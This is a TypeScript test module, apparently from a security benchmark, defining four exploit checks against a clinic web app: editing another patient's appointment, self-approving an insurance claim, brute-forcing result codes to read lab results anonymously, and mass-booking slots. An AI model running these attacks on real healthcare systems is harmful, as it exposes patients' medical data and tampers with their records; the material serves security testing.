import type { Hole } from '../../support/types.ts';
import { moveForm, patient, startOf } from './people.ts';

const moveOfAnother: Hole = {
  id: 'clinic-02',
  async exploit(target) {
    await moveForm(await patient(target, 1), 2, '2029-01-01T00:00');
    return (await startOf(await patient(target, 2))) === '2029-01-01T00:00';
  },
};

const approvedByPatient: Hole = {
  id: 'clinic-04',
  async exploit(target) {
    const owner = await patient(target, 3);
    await owner.json('PATCH', '/api/claims/3', { status: 'approved' });
    return (await owner.get('/api/claims')).json?.[0]?.status === 'approved';
  },
};

const codesInTurn: Hole = {
  id: 'clinic-05',
  async exploit(target) {
    const visitor = target.visitor();
    let read = 0;
    for (let code = 1000; code < 1200; code++)
      if ((await visitor.get(`/api/results?code=${code}`)).status === 200) read++;
    return read >= 20;
  },
};

const everySlot: Hole = {
  id: 'clinic-06',
  async exploit(target) {
    const booker = await patient(target, 5);
    let booked = 0;
    for (let slot = 101; slot < 141; slot += 2)
      if ((await booker.json('POST', `/api/slots/${slot}/book`, {})).status === 200) booked++;
    return booked === 20;
  },
};

export const PATIENTS: Hole[] = [moveOfAnother, approvedByPatient, codesInTurn, everySlot];
